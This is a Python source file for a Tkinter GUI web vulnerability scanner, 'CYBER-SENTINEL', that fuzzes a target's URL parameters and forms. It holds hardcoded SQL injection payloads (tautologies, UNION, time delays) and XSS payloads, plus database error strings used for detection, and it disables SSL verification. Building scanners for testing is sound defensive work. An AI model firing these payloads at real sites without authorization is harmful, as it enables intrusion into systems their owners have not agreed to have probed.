import requests
import json
import time
import threading
import tkinter as tk
from tkinter import scrolledtext, messagebox
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, parse_qs, urlencode
import urllib3

# Professional setup: Ignore SSL and hide warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Modular Knowledge Base Import
try:
    from knowledge_base import VULN_DETAILS, DEFAULT_ADVICE
except ImportError:
    VULN_DETAILS = {}
    DEFAULT_ADVICE = {
        "impact": "Security misconfiguration detected.",
        "fix": "Review server logs and follow security best practices.",
        "severity": "Medium"
    }

class UniversalCyberSentinel:
    def __init__(self, root):
        self.root = root
        self.root.title("CYBER-SENTINEL v12.0")
        self.root.geometry("600x900")
        self.root.configure(bg="#000000") 

        # --- UI DESIGN (AESTHETIC: NOIR TERMINAL) ---
        self.bg = "#000000"
        self.fg = "#FFFFFF" 
        self.font_main = ("Courier", 10)
        self.font_header = ("Courier", 24, "bold")

        tk.Label(root, text="SYSTEM AUDITOR", font=self.font_header, bg=self.bg, fg=self.fg).pack(pady=20)
        
        input_frame = tk.Frame(root, bg=self.bg)
        input_frame.pack(pady=5, fill="x", padx=40)
        tk.Label(input_frame, text="TARGET_IDENTIFIED:", font=self.font_main, bg=self.bg, fg=self.fg).pack(anchor="w")
        self.url_entry = tk.Entry(input_frame, font=self.font_main, bg="#111", fg=self.fg, insertbackground="white", borderwidth=1, relief="solid")
        self.url_entry.insert(0, "https://demo.testfire.net/search.jsp?query=test")
        self.url_entry.pack(pady=10, fill="x")

        self.scan_btn = tk.Button(root, text="[ EXECUTE MISSION ]", font=self.font_main, command=self.start_thread, 
                                  bg=self.fg, fg=self.bg, relief="flat", padx=20, pady=10, activebackground="#ccc")
        self.scan_btn.pack(pady=10)

        self.console = scrolledtext.ScrolledText(root, bg=self.bg, fg=self.fg, font=self.font_main, borderwidth=0, padx=10, pady=10)
        self.console.pack(pady=20, padx=20, fill="both", expand=True)

        # --- ENGINE CONFIGURATION ---
        self.session = requests.Session()
        self.session.verify = False 
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) HTTPS-Auditor/1.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Connection": "keep-alive"
        })

        # --- YOUR HEAVYWEIGHT PAYLOADS INTEGRATED ---
        self.sqli_payloads = [
            "' OR 1=1 --", "admin' --", "' UNION SELECT 1,2,3 --", "1' ORDER BY 10 --",
            "') OR ('1'='1", "1/0", "'; WAITFOR DELAY '0:0:5'--", "OR 1=1#", "admin'/*", "' AND 1=1 --"
        ]
        self.xss_payloads = [
            "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
            "javascript:alert(1)", "\"><script>alert(1)</script>", "<details open ontoggle=alert(1)>",
            "<video><source onerror=alert(1)>", "<body onload=alert(1)>", "<iframe src='javascript:alert(1)'>",
            "<math><script>alert(1)</script>"
        ]
        self.db_errors = [
            "SQL syntax", "mysql_fetch", "PostgreSQL Error", "ORA-01756", "SQLite3::Exception", 
            "JDBC Driver", "System.Data.SqlClient", "Invision Power Board Database Error",
            "Dynamic SQL Error", "valid MySQL result"
        ]
        self.findings = []

    def write(self, msg):
        self.console.insert(tk.END, msg + "\n")
        self.console.see(tk.END)

    def log_issue(self, f_type, url, evidence):
        with threading.Lock():
            if any(f['url'] == url and f['type'] == f_type for f in self.findings): return
            kb = VULN_DETAILS.get(f_type, DEFAULT_ADVICE)
            severity = kb.get('severity', 'High')
            
            finding = {
                "type": f_type, "url": url, "severity": severity,
                "impact": kb['impact'], "action": kb['fix'],
                "evidence": evidence, "time": time.ctime()
            }
            self.findings.append(finding)
            self.write(f"\n[!] ALERT: {severity.upper()} ISSUE DETECTED")
            self.write(f"    TYPE: {f_type}")

    def fetch(self, url, timeout=60):
        for attempt in range(2):
            try:
                res = self.session.get(url, timeout=timeout, allow_redirects=True)
                if res.ok: return res
            except Exception:
                time.sleep(2)
        return None

    def attack_logic(self, url, html):
        soup = BeautifulSoup(html, 'html.parser')
        
        # 1. URL Parameter Fuzzing
        if "?" in url:
            self.write("[*] Testing URL parameters...")
            params = parse_qs(urlparse(url).query)
            for p in params:
                for payload in self.sqli_payloads:
                    test_url = url.replace(params[p][0], payload)
                    r = self.fetch(test_url)
                    if r and any(err.lower() in r.text.lower() for err in self.db_errors):
                        self.log_issue("SQL Injection", test_url, payload)
                        return

        # 2. Form Fuzzing
        for form in soup.find_all('form'):
            action = urljoin(url, form.get('action', ''))
            self.write(f"[*] Analyzing Form: {action}")
            inputs = [i.get('name') for i in form.find_all(['input', 'textarea']) if i.get('name')]
            if not inputs: continue

            # Test SQLi on forms
            for payload in self.sqli_payloads:
                try:
                    data = {name: payload for name in inputs}
                    r = self.session.post(action, data=data, timeout=10)
                    if r and any(err.lower() in r.text.lower() for err in self.db_errors):
                        self.log_issue("SQL Injection", action, payload)
                        break
                except: pass

            # Test XSS on forms
            for payload in self.xss_payloads:
                try:
                    data = {name: payload for name in inputs}
                    r = self.session.post(action, data=data, timeout=10)
                    if r and payload in r.text:
                        self.log_issue("XSS Reflection", action, payload)
                        break
                except: pass

    def perform_audit(self):
        target = self.url_entry.get().strip()
        self.scan_btn.config(state="disabled", text="[ PROCESSING... ]")
        self.console.delete('1.0', tk.END)
        self.findings = []
        
        self.write("--- INITIATING SYSTEM AUDIT ---")
        self.write(f"TARGET_HOST: {urlparse(target).netloc}\n")

        res = self.fetch(target)
        if res:
            self.write(f"[+] CONNECTION ESTABLISHED: Analyzing data.")
            if "Content-Security-Policy" not in res.headers:
                self.log_issue("Missing CSP Header", target, "Header Absent")
            self.attack_logic(target, res.text)
        else:
            self.write("\n[X] NETWORK FAILURE: Target Unreachable.")

        # --- EXECUTIVE SUMMARY OUTPUT ---
        self.write("\n" + "="*45)
        self.write("       OFFICIAL SECURITY AUDIT REPORT")
        self.write("="*45)
        
        if not self.findings:
            self.write("\n[+] No vulnerabilities detected on this host.")
        else:
            for i, f in enumerate(self.findings, 1):
                self.write(f"\nFINDING #{i}: {f['type']}")
                self.write(f"  - SEVERITY: {f['severity']}")
                self.write(f"  - IMPACT:   {f['impact']}")
                self.write(f"  - ACTION:   {f['action']}")
                self.write(f"  - LOCATION: {f['url']}")
                self.write("-" * 30)

        self.write("\n" + "="*45)
        self.write(f" AUDIT COMPLETE | ISSUES: {len(self.findings)}")
        self.write("="*45)
        
        with open("audit_report.json", "w") as f:
            json.dump(self.findings, f, indent=4)
        
        self.scan_btn.config(state="normal", text="[ EXECUTE MISSION ]")

    def start_thread(self):
        threading.Thread(target=self.perform_audit, daemon=True).start()

if __name__ == "__main__":
    root = tk.Tk()
    root.configure(bg="#000000")
    app = UniversalCyberSentinel(root)
    root.mainloop()